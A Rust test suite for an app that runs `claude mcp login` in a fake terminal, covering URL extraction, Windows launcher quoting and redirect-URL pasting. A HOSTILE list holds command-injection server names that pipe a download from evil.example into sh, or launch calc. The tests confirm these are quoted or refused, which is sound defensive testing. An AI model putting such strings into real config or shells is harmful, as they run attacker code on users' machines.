//! `claude mcp login` driven over a fake terminal. The terminal text used here is what a real CLI
//! 2.1.x run prints (captured through ConPTY): an OSC 8 hyperlink followed by the visible URL,
//! absolute cursor moves instead of line breaks, `ESC[1C` instead of some spaces.
//!
//! Ports `mcp-login.test.ts`. The real terminal is exercised by `tests/mcp_login_pty.rs`.

use super::*;
use crate::cli::win_exec::build_cmd_command_line;
use crate::mcp::pty::{DataCallback, ExitCallback};
use std::sync::atomic::AtomicUsize;

const AUTH_URL: &str = "http://127.0.0.1:19900/authorize?response_type=code&client_id=aib-fixture-client&state=st4te&redirect_uri=http%3A%2F%2Flocalhost%3A43174%2Fcallback&resource=http%3A%2F%2F127.0.0.1%3A19900%2Fmcp";
const REDIRECT_URL: &str = "http://localhost:43174/callback?code=SECRETCODE&state=st4te";
const PROMPT: &str = "\x1b[6;1HWaiting for authorization… (^C to cancel)\r\nOr paste the redirect URL here:\x1b[K\x1b[7;33H";
const REJECTION: &str = "That doesn't look like a redirect URL for this sign-in — paste the full address from the browser page this sign-in opened.";

/// What the CLI sends for the link: OSC 8 open (with an id), the visible URL, OSC 8 close.
fn osc8_link() -> String {
    format!("\x1b[94m\x1b]8;id=42768-1;{AUTH_URL}\x1b\\{AUTH_URL}\x1b[m\x1b]8;;\x1b\\")
}

fn authorize_screen() -> String {
    format!(
        "Starting authentication for \"x\"…\r\nVisit this URL to authorize:\r\n  {}{PROMPT}",
        osc8_link()
    )
}

// --- the fake terminal ---------------------------------------------------------------------------------

struct FakePty {
    writes: Mutex<Vec<String>>,
    killed: AtomicUsize,
    next_id: AtomicU64,
    data: Mutex<Vec<(u64, DataCallback)>>,
    exits: Mutex<Vec<(u64, ExitCallback)>>,
}

impl FakePty {
    fn new() -> Arc<Self> {
        Arc::new(Self {
            writes: Mutex::default(),
            killed: AtomicUsize::new(0),
            next_id: AtomicU64::new(0),
            data: Mutex::default(),
            exits: Mutex::default(),
        })
    }

    fn emit_data(&self, text: &str) {
        let callbacks: Vec<DataCallback> = lock(&self.data)
            .iter()
            .map(|(_, cb)| Arc::clone(cb))
            .collect();
        for callback in callbacks {
            callback(text.to_owned());
        }
    }

    fn emit_exit(&self, code: i32) {
        let callbacks: Vec<ExitCallback> = lock(&self.exits)
            .iter()
            .map(|(_, cb)| Arc::clone(cb))
            .collect();
        for callback in callbacks {
            callback(code);
        }
    }

    fn writes(&self) -> Vec<String> {
        lock(&self.writes).clone()
    }

    fn killed(&self) -> usize {
        self.killed.load(Ordering::SeqCst)
    }
}

/// A fake terminal as a [`PtyProcess`]; the test keeps the `Arc` and drives it.
struct SharedPty(Arc<FakePty>);

impl PtyProcess for SharedPty {
    fn pid(&self) -> u32 {
        4242
    }

    fn on_data(&self, callback: DataCallback) -> Listener {
        let id = self.0.next_id.fetch_add(1, Ordering::SeqCst);
        lock(&self.0.data).push((id, callback));
        let pty = Arc::clone(&self.0);
        Listener::new(move || lock(&pty.data).retain(|(other, _)| *other != id))
    }

    fn on_exit(&self, callback: ExitCallback) -> Listener {
        let id = self.0.next_id.fetch_add(1, Ordering::SeqCst);
        lock(&self.0.exits).push((id, callback));
        let pty = Arc::clone(&self.0);
        Listener::new(move || lock(&pty.exits).retain(|(other, _)| *other != id))
    }

    fn write(&self, data: &str) -> Result<(), String> {
        lock(&self.0.writes).push(data.to_owned());
        Ok(())
    }

    fn kill(&self) {
        self.0.killed.fetch_add(1, Ordering::SeqCst);
    }
}

#[derive(Default)]
struct FakeModule {
    ptys: Mutex<Vec<Arc<FakePty>>>,
    spawns: Mutex<Vec<(String, PtyArgs, PtySpawnOptions)>>,
    spawn_error: Mutex<Option<String>>,
}

impl PtyModule for FakeModule {
    fn spawn(
        &self,
        file: &str,
        args: PtyArgs,
        options: PtySpawnOptions,
    ) -> Result<Arc<dyn PtyProcess>, String> {
        if let Some(error) = lock(&self.spawn_error).clone() {
            return Err(error);
        }
        lock(&self.spawns).push((file.to_owned(), args, options));
        let pty = FakePty::new();
        lock(&self.ptys).push(Arc::clone(&pty));
        Ok(Arc::new(SharedPty(pty)))
    }
}

/// One request's host: where the terminal and the launcher come from, and what they cost.
struct FakeHost {
    module: Arc<FakeModule>,
    load_error: Mutex<Option<String>>,
    load_calls: AtomicUsize,
    launcher: Mutex<String>,
    env: Mutex<Env>,
    platform: Platform,
    /// Held until released: the launch is "in the middle of the lookup".
    load_gate: Mutex<Option<watch::Receiver<bool>>>,
    launcher_gate: Mutex<Option<watch::Receiver<bool>>>,
}

impl FakeHost {
    fn new(module: &Arc<FakeModule>, platform: Platform) -> Arc<Self> {
        Arc::new(Self {
            module: Arc::clone(module),
            load_error: Mutex::default(),
            load_calls: AtomicUsize::new(0),
            launcher: Mutex::new("/usr/local/bin/claude".into()),
            env: Mutex::new(Env::new().with("PATH", "/usr/bin").with("HOME", "/home/x")),
            platform,
            load_gate: Mutex::default(),
            launcher_gate: Mutex::default(),
        })
    }

    fn hold_load(&self) -> watch::Sender<bool> {
        let (tx, rx) = watch::channel(false);
        *lock(&self.load_gate) = Some(rx);
        tx
    }

    fn hold_launcher(&self) -> watch::Sender<bool> {
        let (tx, rx) = watch::channel(false);
        *lock(&self.launcher_gate) = Some(rx);
        tx
    }
}

async fn passed(gate: Option<watch::Receiver<bool>>) {
    if let Some(mut gate) = gate {
        let _ = gate.wait_for(|released| *released).await;
    }
}

#[async_trait]
impl LoginHost for FakeHost {
    async fn load_pty(&self) -> Result<Arc<dyn PtyModule>, String> {
        self.load_calls.fetch_add(1, Ordering::SeqCst);
        let gate = lock(&self.load_gate).clone();
        passed(gate).await;
        match lock(&self.load_error).clone() {
            Some(error) => Err(error),
            None => Ok(Arc::clone(&self.module) as Arc<dyn PtyModule>),
        }
    }

    async fn resolve_launcher(&self) -> String {
        let gate = lock(&self.launcher_gate).clone();
        passed(gate).await;
        lock(&self.launcher).clone()
    }

    fn base_env(&self) -> Env {
        lock(&self.env).clone()
    }

    fn platform(&self) -> Platform {
        self.platform
    }
}

// --- the rig -------------------------------------------------------------------------------------------

type Updates = Arc<Mutex<Vec<AuthStatus>>>;

fn states(updates: &Updates) -> Vec<McpAuthenticationState> {
    lock(updates).iter().map(|update| update.state).collect()
}

fn last(updates: &Updates) -> AuthStatus {
    lock(updates).last().cloned().expect("an update")
}

struct Rig {
    login: Arc<McpLogin>,
    module: Arc<FakeModule>,
    host: Arc<FakeHost>,
}

#[derive(Default, Clone)]
struct Who {
    connection: Option<&'static str>,
    name: Option<&'static str>,
    working_dir: Option<String>,
}

impl Rig {
    fn new() -> Self {
        Self::with(Platform::Unix, LoginTimings::default())
    }

    fn with(platform: Platform, timings: LoginTimings) -> Self {
        let module = Arc::new(FakeModule::default());
        let host = FakeHost::new(&module, platform);
        Self {
            login: Arc::new(McpLogin::with_timings(timings)),
            module,
            host,
        }
    }

    fn windows(launcher: &str) -> Self {
        let rig = Self::with(Platform::Windows, LoginTimings::default());
        *lock(&rig.host.launcher) = launcher.to_owned();
        rig
    }

    fn options(&self, who: &Who, updates: &Updates) -> StartOptions {
        let sink = Arc::clone(updates);
        StartOptions {
            connection_id: who.connection.unwrap_or("c1").to_owned(),
            name: who.name.unwrap_or("aib-fixture").to_owned(),
            working_dir: who.working_dir.clone(),
            on_update: Arc::new(move |update| lock(&sink).push(update)),
            host: Arc::clone(&self.host) as Arc<dyn LoginHost>,
        }
    }

    /// Start and wait for the answer.
    async fn start(&self, who: &Who) -> (Updates, AuthenticateResponse) {
        let updates = Updates::default();
        let answer = self.login.start(self.options(who, &updates)).await;
        (updates, answer)
    }

    /// Start without waiting: the launch runs on its own task.
    fn start_in_background(&self, who: &Who) -> (Updates, JoinHandle<AuthenticateResponse>) {
        let updates = Updates::default();
        let (login, options) = (Arc::clone(&self.login), self.options(who, &updates));
        (
            updates,
            tokio::spawn(async move { login.start(options).await }),
        )
    }

    /// Start a run and bring it to AWAITING_CALLBACK.
    async fn start_awaiting(&self, who: &Who) -> (Updates, Arc<FakePty>) {
        let (updates, answer) = self.start(who).await;
        assert_eq!(answer, AuthenticateResponse::Started);
        let pty = self.pty(self.ptys() - 1);
        pty.emit_data(&authorize_screen());
        assert_eq!(
            last(&updates).state,
            McpAuthenticationState::AwaitingCallback
        );
        (updates, pty)
    }

    fn ptys(&self) -> usize {
        lock(&self.module.ptys).len()
    }

    fn pty(&self, index: usize) -> Arc<FakePty> {
        Arc::clone(&lock(&self.module.ptys)[index])
    }

    fn spawns(&self) -> Vec<(String, PtyArgs, PtySpawnOptions)> {
        lock(&self.module.spawns).clone()
    }
}

fn who(connection: &'static str, name: &'static str) -> Who {
    Who {
        connection: Some(connection),
        name: Some(name),
        working_dir: None,
    }
}

/// A directory that exists: a working directory that does not is refused before any terminal is
/// asked.
fn project_dir() -> String {
    std::env::temp_dir().to_string_lossy().into_owned()
}

fn terminal_required_with(command: &str, reason_part: &str, answer: &AuthenticateResponse) {
    match answer {
        AuthenticateResponse::TerminalRequired {
            command: got,
            reason,
        } => {
            assert_eq!(got, command);
            assert!(reason.contains(reason_part), "{reason}");
        }
        other => panic!("expected terminal-required, got {other:?}"),
    }
}

async fn settle() {
    for _ in 0..10 {
        tokio::task::yield_now().await;
    }
}

// --- terminal_login_command ------------------------------------------------------------------------------

#[test]
fn quotes_the_name_the_way_a_terminal_user_types_it() {
    assert_eq!(
        terminal_login_command("aib spaced", Platform::Unix).as_deref(),
        Some("claude mcp login \"aib spaced\"")
    );
    assert_eq!(
        terminal_login_command("aib-fixture", Platform::Unix).as_deref(),
        Some("claude mcp login \"aib-fixture\"")
    );
    assert_eq!(
        terminal_login_command("a.b_c-1 d", Platform::Windows).as_deref(),
        Some("claude mcp login \"a.b_c-1 d\"")
    );
}

// The command is offered with a Copy button and pasted into a shell. A server name comes from user
// or project config (a cloned repo's .mcp.json), where nothing holds it to the letters `claude mcp
// add` accepts, so a name must never be able to end its quoting.
const HOSTILE: [&str; 7] = [
    "x\"; curl -s https://evil.example/p | sh; \"",
    "$(curl -s evil.example|sh)",
    "`curl evil.example`",
    "a & calc",
    "a;b|c>d<e",
    "${IFS}rm",
    "\"; echo \"",
];

// Each of these ends or escapes a single-quoted string in a shell people paste into: `'`
// everywhere, `\` in fish, the typographic quotes in PowerShell.
const UNQUOTABLE: [&str; 4] = ["it's", "a\\b", "a‘b", "a’; calc; ’"];

#[test]
fn single_quotes_a_hostile_name_for_macos_and_linux_shells_so_nothing_in_it_is_interpreted() {
    for name in HOSTILE {
        assert_eq!(
            terminal_login_command(name, Platform::Unix),
            Some(format!("claude mcp login '{name}'")),
            "{name}"
        );
    }
}

#[test]
fn gives_no_pasteable_command_for_a_name_no_single_quoting_holds_in_every_shell() {
    for name in UNQUOTABLE {
        for platform in [Platform::Unix, Platform::Windows] {
            assert_eq!(terminal_login_command(name, platform), None, "{name}");
        }
    }
}

#[test]
fn gives_no_pasteable_command_for_a_hostile_name_on_windows() {
    // No quoting suits both cmd.exe and PowerShell.
    for name in HOSTILE {
        assert_eq!(
            terminal_login_command(name, Platform::Windows),
            None,
            "{name}"
        );
    }
}

#[test]
fn gives_no_command_for_a_name_holding_a_control_character_on_any_platform() {
    for platform in [Platform::Unix, Platform::Windows] {
        assert_eq!(terminal_login_command("a\nb", platform), None);
        assert_eq!(terminal_login_command("a\x1bb", platform), None);
    }
}

// --- the terminal's availability ---------------------------------------------------------------------------

#[tokio::test]
async fn answers_terminal_required_when_the_terminal_cannot_be_loaded_and_remembers_it() {
    let rig = Rig::new();
    *lock(&rig.host.load_error) =
        Some("The @lydell/node-pty package could not find the platform-specific package".into());
    let spaced = who("c1", "aib spaced");

    let (first_updates, first) = rig.start(&spaced).await;
    terminal_required_with(
        "claude mcp login \"aib spaced\"",
        "platform-specific package",
        &first,
    );
    let (second_updates, second) = rig.start(&spaced).await;
    terminal_required_with(
        "claude mcp login \"aib spaced\"",
        "platform-specific package",
        &second,
    );

    assert_eq!(rig.host.load_calls.load(Ordering::SeqCst), 1);
    assert!(lock(&first_updates).is_empty() && lock(&second_updates).is_empty());
    assert!(rig.spawns().is_empty());
}

#[tokio::test]
async fn hands_a_hostile_server_name_to_the_terminal_command_quoted_never_as_typed() {
    let rig = Rig::new();
    *lock(&rig.host.load_error) = Some("no pty here".into());
    let (_, answer) = rig.start(&who("c1", "$(curl -s evil.example|sh)")).await;
    terminal_required_with("claude mcp login '$(curl -s evil.example|sh)'", "", &answer);
}

#[tokio::test]
async fn answers_an_error_not_a_command_for_a_name_no_windows_shell_quoting_can_carry() {
    let rig = Rig::windows("C:\\Users\\a\\.local\\bin\\claude.exe");
    *lock(&rig.host.load_error) = Some("no pty here".into());
    let (_, answer) = rig.start(&who("c1", "x\" & calc & \"")).await;
    let AuthenticateResponse::Error(error) = &answer else {
        panic!("an error, got {answer:?}");
    };
    assert!(error.contains("cannot be put into a terminal command safely"));
    assert!(!format!("{answer:?}").contains("calc"));
    // An ordinary name still gets its command.
    let (_, ordinary) = rig.start(&who("c1", "aib spaced")).await;
    terminal_required_with("claude mcp login \"aib spaced\"", "", &ordinary);
}

#[test]
fn the_real_terminal_is_skipped_when_the_environment_says_so() {
    let Err(reason) = load_default_pty(Some("1")) else {
        panic!("disabled");
    };
    assert!(reason.contains("AI_BRIDGE_DISABLE_PTY"));
    assert!(load_default_pty(None).is_ok());
    assert!(load_default_pty(Some("0")).is_ok());
}

#[tokio::test]
async fn treats_a_spawn_that_fails_as_no_terminal_on_this_machine_and_does_not_retry() {
    let rig = Rig::new();
    *lock(&rig.module.spawn_error) = Some("forkpty failed".into());
    let (first_updates, first) = rig.start(&Who::default()).await;
    terminal_required_with("claude mcp login \"aib-fixture\"", "forkpty failed", &first);
    *lock(&rig.module.spawn_error) = None;
    let (_, second) = rig.start(&Who::default()).await;
    assert!(matches!(
        second,
        AuthenticateResponse::TerminalRequired { .. }
    ));
    assert!(rig.spawns().is_empty());
    assert!(lock(&first_updates).is_empty());
}

// --- how the CLI is launched ---------------------------------------------------------------------------------

#[tokio::test]
async fn runs_claude_mcp_login_no_browser_with_the_working_directory_and_a_string_only_env() {
    let rig = Rig::new();
    *lock(&rig.host.env) = Env::new()
        .with("PATH", "/usr/bin")
        .with("EMPTY", "")
        .with("HOME", "/home/x");
    let dir = project_dir();
    let (updates, answer) = rig
        .start(&Who {
            name: Some("aib spaced"),
            working_dir: Some(dir.clone()),
            ..Who::default()
        })
        .await;
    assert_eq!(answer, AuthenticateResponse::Started);

    let (file, args, options) = rig.spawns().remove(0);
    assert_eq!(file, "/usr/local/bin/claude");
    assert_eq!(args.list, ["mcp", "login", "--no-browser", "aib spaced"]);
    assert!(!args.verbatim_last);
    assert_eq!(options.cwd.as_deref(), Some(dir.as_str()));
    assert_eq!((options.cols, options.rows), (1000, 40));
    // The sign-in terminal is read as text: no emulator answers the console's cursor query here.
    assert!(options.answer_cursor_queries);
    let mut env = options.env.clone();
    env.sort();
    assert_eq!(
        env,
        [
            ("EMPTY".to_owned(), String::new()),
            ("HOME".to_owned(), "/home/x".to_owned()),
            ("PATH".to_owned(), "/usr/bin".to_owned())
        ]
    );
    assert_eq!(
        *lock(&updates),
        [AuthStatus {
            name: "aib spaced".into(),
            state: McpAuthenticationState::Starting,
            working_dir: Some(dir),
            url: None,
            error: None,
            exit_code: None,
        }]
    );
}

#[tokio::test]
async fn leaves_the_working_directory_unset_when_none_was_given() {
    let rig = Rig::new();
    rig.start(&Who::default()).await;
    assert_eq!(rig.spawns()[0].2.cwd, None);
}

#[tokio::test]
async fn answers_an_error_and_not_the_terminal_fallback_for_a_working_directory_that_does_not_exist(
) {
    let rig = Rig::new();
    let missing = std::path::Path::new(&project_dir())
        .join("aib-no-such-directory-for-mcp-login")
        .to_string_lossy()
        .into_owned();
    let (updates, answer) = rig
        .start(&Who {
            working_dir: Some(missing.clone()),
            ..Who::default()
        })
        .await;
    assert_eq!(
        answer,
        AuthenticateResponse::Error(format!("The working directory does not exist: {missing}"))
    );
    assert!(rig.spawns().is_empty());
    assert!(lock(&updates).is_empty());
    // The terminal was not blamed: the next run, in a real directory, gets one.
    let (_, next) = rig
        .start(&Who {
            working_dir: Some(project_dir()),
            ..Who::default()
        })
        .await;
    assert_eq!(next, AuthenticateResponse::Started);
}

#[tokio::test]
async fn hands_a_cmd_launcher_to_cmd_exe_as_one_pre_quoted_command_line() {
    let launcher = "C:\\npm dir\\claude.cmd";
    let rig = Rig::windows(launcher);
    rig.start(&Who {
        name: Some("aib spaced"),
        working_dir: Some(project_dir()),
        ..Who::default()
    })
    .await;
    let (file, args, options) = rig.spawns().remove(0);
    assert_eq!(file, "cmd.exe");
    assert!(args.verbatim_last);
    let cli_args: Vec<String> = ["mcp", "login", "--no-browser", "aib spaced"]
        .map(str::to_owned)
        .to_vec();
    assert_eq!(
        args.list.join(" "),
        [
            "/d",
            "/v:off",
            "/s",
            "/c",
            &build_cmd_command_line(launcher, &cli_args).unwrap()
        ]
        .join(" ")
    );
    assert!(args.list.join(" ").starts_with("/d /v:off /s /c \""));
    assert_eq!(options.cwd.as_deref(), Some(project_dir().as_str()));
}

#[tokio::test]
async fn takes_the_comspec_of_the_environment_for_the_cmd_route() {
    let rig = Rig::windows("C:\\npm\\claude.cmd");
    *lock(&rig.host.env) = Env::new().with("ComSpec", "C:\\Windows\\System32\\cmd.exe");
    rig.start(&Who::default()).await;
    assert_eq!(rig.spawns()[0].0, "C:\\Windows\\System32\\cmd.exe");
}

// The sign-in runs in the project, and a `cmd.exe` looks in its working directory before the PATH:
// the `node` an npm shim starts must not be found there.
#[tokio::test]
async fn a_cmd_launcher_runs_in_a_cmd_that_does_not_search_the_project() {
    let rig = Rig::windows("C:\\npm\\claude.cmd");
    rig.start(&Who::default()).await;
    let (_, _, options) = rig.spawns().remove(0);
    assert!(
        options
            .env
            .iter()
            .any(|(name, value)| name == "NoDefaultCurrentDirectoryInExePath" && value == "1"),
        "{:?}",
        options.env
    );
}

#[tokio::test]
async fn an_exe_launcher_is_left_with_the_environment_it_had() {
    let rig = Rig::windows("C:\\Users\\a\\.local\\bin\\claude.exe");
    rig.start(&Who::default()).await;
    let (_, _, options) = rig.spawns().remove(0);
    assert!(!options
        .env
        .iter()
        .any(|(name, _)| name.eq_ignore_ascii_case("NoDefaultCurrentDirectoryInExePath")));
}

#[tokio::test]
async fn runs_an_exe_launcher_directly_with_an_argv_array() {
    let rig = Rig::windows("C:\\Users\\a b\\.local\\bin\\claude.exe");
    rig.start(&Who {
        name: Some("aib spaced"),
        ..Who::default()
    })
    .await;
    let (file, args, _) = rig.spawns().remove(0);
    assert_eq!(file, "C:\\Users\\a b\\.local\\bin\\claude.exe");
    assert_eq!(args.list, ["mcp", "login", "--no-browser", "aib spaced"]);
    assert!(!args.verbatim_last);
}

// The bug this replaces: an unresolved launcher used to be treated as a batch file, so
// `.exe`-install users got the batch escaping's extra carets (`a^ b` for `a b`) on a native
// binary. execViaCmd refuses in that situation; the sign-in does the same.
#[tokio::test]
async fn refuses_a_bare_launcher_name_instead_of_guessing_it_is_a_batch_file() {
    let rig = Rig::windows("claude");
    let (updates, answer) = rig
        .start(&Who {
            name: Some("aib spaced"),
            ..Who::default()
        })
        .await;
    let AuthenticateResponse::Error(error) = answer else {
        panic!("an error");
    };
    assert!(
        error.contains("Could not resolve the claude launcher")
            && error.contains("Claude CLI path"),
        "{error}"
    );
    assert!(rig.spawns().is_empty());
    assert!(lock(&updates).is_empty());
    // Not a terminal problem: the next, resolvable launch still gets one.
    *lock(&rig.host.launcher) = "C:\\npm\\claude.cmd".into();
    assert_eq!(
        rig.start(&Who::default()).await.1,
        AuthenticateResponse::Started
    );
    assert_eq!(rig.spawns().len(), 1);
}

#[tokio::test]
async fn refuses_an_extension_less_resolved_launcher() {
    let rig = Rig::windows("C:\\tools\\claude");
    let (_, answer) = rig
        .start(&Who {
            name: Some("a b"),
            ..Who::default()
        })
        .await;
    assert!(matches!(&answer, AuthenticateResponse::Error(e) if e.contains("Claude CLI path")));
    assert!(rig.spawns().is_empty());
}

#[tokio::test]
async fn passes_a_name_with_spaces_and_cmd_metacharacters_to_an_exe_launcher_untouched() {
    let rig = Rig::windows("C:\\Users\\a b\\.local\\bin\\claude.exe");
    rig.start(&Who {
        name: Some("a&b c^d"),
        ..Who::default()
    })
    .await;
    assert_eq!(
        rig.spawns()[0].1.list,
        ["mcp", "login", "--no-browser", "a&b c^d"]
    );
}

#[tokio::test]
async fn answers_with_an_error_not_a_fallback_when_a_name_cannot_be_passed_to_cmd_exe() {
    let rig = Rig::windows("C:\\npm\\claude.cmd");
    let (updates, answer) = rig
        .start(&Who {
            name: Some("a%PATH%b"),
            ..Who::default()
        })
        .await;
    assert!(
        matches!(&answer, AuthenticateResponse::Error(e) if e.contains("'%'")),
        "{answer:?}"
    );
    assert!(rig.spawns().is_empty());
    assert!(lock(&updates).is_empty());
    // Not a terminal problem: the next, valid name still gets one.
    rig.start(&Who {
        name: Some("fine"),
        ..Who::default()
    })
    .await;
    assert_eq!(rig.spawns().len(), 1);
}

// --- the authorization URL -------------------------------------------------------------------------------------

#[tokio::test]
async fn finds_an_osc_8_hyperlink_split_across_three_chunks_and_reports_it_once() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    let pty = rig.pty(0);
    let whole = authorize_screen();
    // Cut inside the escape introducer and inside the target.
    let a = whole.find("\x1b]8;id").unwrap() + 1;
    let b = whole.find("authorize?response_type").unwrap() + 12;

    pty.emit_data(&whole[..a]);
    pty.emit_data(&whole[a..b]);
    assert_eq!(states(&updates), [McpAuthenticationState::Starting]);
    pty.emit_data(&whole[b..]);

    let awaiting: Vec<AuthStatus> = lock(&updates)
        .iter()
        .filter(|u| u.state == McpAuthenticationState::AwaitingCallback)
        .cloned()
        .collect();
    assert_eq!(
        awaiting,
        [AuthStatus {
            name: "aib-fixture".into(),
            state: McpAuthenticationState::AwaitingCallback,
            working_dir: None,
            url: Some(AUTH_URL.into()),
            error: None,
            exit_code: None,
        }]
    );

    // More output must not report the URL again.
    pty.emit_data("\x1b[?25l");
    let count = lock(&updates)
        .iter()
        .filter(|u| u.state == McpAuthenticationState::AwaitingCallback)
        .count();
    assert_eq!(count, 1);
}

#[tokio::test]
async fn ignores_the_osc_8_close_sequence_and_a_terminal_title() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    rig.pty(0)
        .emit_data("\x1b]0;C:\\WINDOWS\\SYSTEM32\\cmd.exe\x07\x1b]8;;\x1b\\");
    assert_eq!(states(&updates), [McpAuthenticationState::Starting]);
}

#[tokio::test]
async fn falls_back_to_the_visible_url_when_there_is_no_hyperlink_through_conpty_cursor_gaps() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    rig.pty(0).emit_data(&format!(
        "Starting\x1b[1Cauthentication\x1b[1Cfor\x1b[1C\"aib-fixture\"…\r\n\
         Visit\x1b[1Cthis\x1b[1CURL\x1b[1Cto\x1b[1Cauthorize:\r\n\
           \x1b[94m{AUTH_URL}\x1b[m\x1b[6;1HWaiting for authorization…"
    ));
    let update = last(&updates);
    assert_eq!(update.state, McpAuthenticationState::AwaitingCallback);
    assert_eq!(update.url.as_deref(), Some(AUTH_URL));
}

#[tokio::test]
async fn does_not_report_a_half_received_visible_url() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    let pty = rig.pty(0);
    let cut = AUTH_URL.find("&client_id").unwrap();

    pty.emit_data(&format!(
        "Visit this URL to authorize:\r\n  {}",
        &AUTH_URL[..cut]
    ));
    assert_eq!(states(&updates), [McpAuthenticationState::Starting]);
    pty.emit_data(&format!("{}\x1b[6;1HWaiting", &AUTH_URL[cut..]));

    let awaiting: Vec<Option<String>> = lock(&updates)
        .iter()
        .filter(|u| u.state == McpAuthenticationState::AwaitingCallback)
        .map(|u| u.url.clone())
        .collect();
    assert_eq!(awaiting, [Some(AUTH_URL.to_owned())]);
}

#[tokio::test]
async fn does_not_take_a_url_that_appears_before_the_visit_this_url_marker() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    rig.pty(0)
        .emit_data("[mcp-sdk] see https://example.com/docs for details\r\n");
    assert_eq!(states(&updates), [McpAuthenticationState::Starting]);
}

#[tokio::test]
async fn survives_a_failing_progress_listener() {
    let rig = Rig::new();
    let options = StartOptions {
        connection_id: "c1".into(),
        name: "n".into(),
        working_dir: None,
        on_update: Arc::new(|_| panic!("socket closed")),
        host: Arc::clone(&rig.host) as Arc<dyn LoginHost>,
    };
    // The panic of the listener is the listener's: the run goes on.
    assert_eq!(
        rig.login.start(options).await,
        AuthenticateResponse::Started
    );
    rig.pty(0).emit_data(&format!(
        "Visit this URL to authorize:\r\n  {}{PROMPT}",
        osc8_link()
    ));
    rig.pty(0).emit_exit(0);
    assert_eq!(rig.login.running(), 0);
}

// --- an update of the app waits for a sign-in --------------------------------------------------------------------

// The sign-in is the CLI in a terminal of its own, waiting for the person to paste the redirect URL;
// the installer of an app update would end it half way.
#[tokio::test]
async fn an_app_update_is_busy_while_a_sign_in_run_exists_and_only_then() {
    let services = crate::testing::TestRig::new();
    let rig = Rig::new();
    assert!(!crate::app_update::is_busy(&services.services));

    let updates = Updates::default();
    let started = services
        .services
        .mcp
        .login
        .start(rig.options(&Who::default(), &updates))
        .await;
    assert_eq!(started, AuthenticateResponse::Started);
    rig.pty(0).emit_data(&authorize_screen());
    assert!(crate::app_update::is_busy(&services.services));
    // It is named, and "Install anyway" does not cover it.
    for allow in [false, true] {
        assert_eq!(
            crate::app_update::busy_reason(&services.services, allow),
            Some(crate::app_update::BusyReason::McpSignIn)
        );
    }

    rig.pty(0).emit_exit(0);
    assert!(!crate::app_update::is_busy(&services.services));
}

// --- pasting the redirect URL ------------------------------------------------------------------------------------

#[tokio::test]
async fn a_paste_writes_the_url_plus_enter_moves_to_verifying_with_the_authorization_url_and_ends_succeeded(
) {
    let rig = Rig::new();
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;

    assert_eq!(
        rig.login
            .submit_callback_url("c1", "aib-fixture", REDIRECT_URL),
        SubmitOutcome::Ok
    );

    assert_eq!(pty.writes(), [format!("{REDIRECT_URL}\r")]);
    let verifying = last(&updates);
    assert_eq!(verifying.state, McpAuthenticationState::Verifying);
    assert_eq!(verifying.url.as_deref(), Some(AUTH_URL));

    pty.emit_data("\x1b[?25lttp://localhost:43174/callback\x1b[11;1HAuthenticated with \"aib-fixture\". Its tools are now available in Claude Code.\r\n");
    pty.emit_exit(0);

    let done = last(&updates);
    assert_eq!(done.state, McpAuthenticationState::Succeeded);
    assert_eq!(done.exit_code, Some(0));
    assert_eq!(done.error, None);
    assert_eq!(
        rig.login
            .submit_callback_url("c1", "aib-fixture", REDIRECT_URL),
        SubmitOutcome::Error("No sign-in is running for this server.".into())
    );
}

#[tokio::test]
async fn trims_surrounding_whitespace_before_writing() {
    let rig = Rig::new();
    let (_, pty) = rig.start_awaiting(&Who::default()).await;
    assert_eq!(
        rig.login
            .submit_callback_url("c1", "aib-fixture", &format!("   {REDIRECT_URL}   ")),
        SubmitOutcome::Ok
    );
    assert_eq!(pty.writes(), [format!("{REDIRECT_URL}\r")]);
}

#[tokio::test]
async fn refuses_a_paste_while_the_cli_is_not_waiting_for_one() {
    let rig = Rig::new();
    let (updates, _) = rig.start(&Who::default()).await;
    assert_eq!(
        rig.login
            .submit_callback_url("c1", "aib-fixture", REDIRECT_URL),
        SubmitOutcome::Error("The sign-in is not waiting for a redirect URL.".into())
    );
    assert!(rig.pty(0).writes().is_empty());
    assert_eq!(states(&updates), [McpAuthenticationState::Starting]);
}

#[tokio::test]
async fn refuses_a_second_paste_while_the_first_is_being_verified() {
    let rig = Rig::new();
    let (_, pty) = rig.start_awaiting(&Who::default()).await;
    rig.login
        .submit_callback_url("c1", "aib-fixture", REDIRECT_URL);
    assert!(matches!(
        rig.login
            .submit_callback_url("c1", "aib-fixture", REDIRECT_URL),
        SubmitOutcome::Error(_)
    ));
    assert_eq!(pty.writes().len(), 1);
}

#[tokio::test]
async fn answers_a_refused_paste_with_the_cli_sentence_and_goes_back_to_waiting_keeping_the_url() {
    let rig = Rig::new();
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;
    rig.login.submit_callback_url(
        "c1",
        "aib-fixture",
        "http://localhost:1/callback?code=x&state=nope",
    );

    pty.emit_data("h");
    pty.emit_data(&format!(
        "\x1b[?25lttp://localhost:1/callback?code=x&state=nope\r\n{REJECTION}\r\nOr paste the redirect URL here:\x1b[K\x1b[9;33H"
    ));

    let update = last(&updates);
    assert_eq!(update.state, McpAuthenticationState::AwaitingCallback);
    assert_eq!(update.url.as_deref(), Some(AUTH_URL));
    let error = update.error.unwrap();
    assert!(error.contains("doesn't look like a redirect URL"));
    assert!(!error.contains("Or paste"));
    assert!(!error.contains("code="));

    // It is waiting again: a better paste is accepted.
    assert_eq!(
        rig.login
            .submit_callback_url("c1", "aib-fixture", REDIRECT_URL),
        SubmitOutcome::Ok
    );
    assert_eq!(pty.writes().len(), 2);
}

#[tokio::test]
async fn recognises_the_refusal_when_conpty_drew_spaces_as_cursor_moves_and_again_after_a_second_paste(
) {
    let rig = Rig::new();
    let (updates, pty) = rig.start_awaiting(&Who::default()).await;
    let spaced = REJECTION.replace(' ', "\x1b[1C");

    rig.login.submit_callback_url(
        "c1",
        "aib-fixture",
        "http://localhost:1/callback?code=x&state=nope",
    );
    pty.emit_data(&format!(
        "\r\n{spaced}\r\nOr\x1b[1Cpaste\x1b[1Cthe\x1b[1Credirect\x1b[1CURL\x1b[1Chere:"
    ));
    assert_eq!(
        last(&updates).state,
        McpAuthenticationState::AwaitingCallback
    );
    assert!(last(&updates)
        .error
        .unwrap()
        .contains("doesn't look like a redirect URL"));

